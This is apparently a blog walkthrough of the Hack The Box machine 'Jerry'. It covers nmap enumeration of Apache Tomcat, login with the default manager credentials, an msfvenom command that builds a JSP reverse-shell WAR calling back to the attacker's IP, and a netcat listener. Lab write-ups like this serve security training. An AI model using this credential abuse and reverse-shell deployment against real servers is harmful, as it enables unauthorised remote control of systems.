---
title: Jerry
date: '2026-11-26'
summary: 'From Tomcat enumeration to a SYSTEM shell: exposed credentials and a deployed
  WAR file.'
tags:
- Web security
- Apache Tomcat
- Windows
platform: Hack The Box
os: Windows
status: retired
published: true
eligibility_source: https://www.hackthebox.com/machines/jerry
---

------------------------------------------------------------------------

Jerry is an beginner-friendly, easy-difficulty rated machine. It includes a misconfigured Apache Tomcat application that provides credentials to the Web Application manager which allows us to upload a Web Application Archive File with a crafted reverse shell code that in turn provides access to the Windows host machine.

*Image 1 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/1*UenbySvk04UviMqg1r6LRA.png)

<https://app.hackthebox.com/machines/Jerry>

### Enumeration

``` bash
nmap -p- --min-rate=1000 -oN nmap.txt 10.129.88.249
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-26 10:14 -0500
Nmap scan report for 10.129.88.249
Host is up (0.34s latency).
Not shown: 65534 filtered tcp ports (no-response)
PORT     STATE SERVICE
8080/tcp open  http-proxy

Nmap done: 1 IP address (1 host up) scanned in 132.65 seconds
```

``` bash
nmap -sCV -p8080 10.129.88.249            
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-26 10:18 -0500
Nmap scan report for 10.129.88.249
Host is up (0.34s latency).

PORT     STATE SERVICE VERSION
8080/tcp open  http    Apache Tomcat/Coyote JSP engine 1.1
|_http-favicon: Apache Tomcat
|_http-title: Apache Tomcat/7.0.88
|_http-server-header: Apache-Coyote/1.1

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 19.57 seconds
```

From the output, the machine exposes port 8080 which seems to be running Apache Tomcat Web Server Application, version 7.0.88

<http://10.129.88.249:8080/>

*Image 2 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/1*vmrBDlmMyLcCFz9vMSGLrQ.png)

During navigation, I found out that the application is misconfigured and exposes Tomcats default logins tomcat:s3cret after clicking on the Manage App button.

*Image 3 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/1*Gfoz9EzYdFntdpEJaef6-g.png)

The page is protected by a Basic HTTP Authentication form. Using the credentials, I gained access to the applications dashboard.

*Image 4 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/1*f__M-iqQg0WDpqfydhgOig.png)

Tomcats Web Application Manager allows .war file uploads. WAR uploads are allowed since Java Web Applications can contain many files including jsp(s), servlets, images and so on. Taking advantage of this, I crafted a reverse-shell payload using Metasploit’s msfvenom.

``` bash
msfvenom -p java/jsp_shell_reverse_tcp lhost=10.10.14.243 lport=1234 -f war > shell.war
```

[Hacktricks](https://www.hackingarticles.in/tomcat-penetration-testing/) provides a well-documented process of attacking Apache Tomcat.

The payload above creates a file, Java web application compatible shell.war that initiates a reverse-shell connection back to my host machine.

I uploaded the shell.war, deployed it.

*Image 5 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/1*v-FpcNtukDM0H2TJdom_-w.png)

**Netcat listener**

I set up a netcat listener on my machine which captured the reverse-shell after executing the uploaded file.

``` bash
nc -nlvp 1234
```

*Image 6 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/1*bFtO3I9yIrgPivBEIBl4Ew.png)

**Root Flag**

Navigated to the Administrator’s user account where both user and root flags were.

*Image 7 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/1*wQXBkKPwsK1z99OOf8JeAg.png)

Happy Hacking!

Tagged in <a href="https://medium.com/tag/cybersecurity" class="p-tag">Cybersecurity</a>, <a href="https://medium.com/tag/hackthebox-walkthrough" class="p-tag">Hackthebox Walkthrough</a>, <a href="https://medium.com/tag/hacking" class="p-tag">Hacking</a>, <a href="https://medium.com/tag/ethical-hacking" class="p-tag">Ethical Hacking</a>, <a href="https://medium.com/tag/apache-tomcat" class="p-tag">Apache Tomcat</a>

By <a href="https://medium.com/@cyb3rk1ngg" class="p-author h-card">knjoroge</a> on [November 26, 2026](https://medium.com/p/55cc8c416a9e).

<a href="https://medium.com/@cyb3rk1ngg/jerry-htb-55cc8c416a9e" class="p-canonical">Canonical link</a>

Exported from [Medium](https://medium.com) on November 26, 2026.
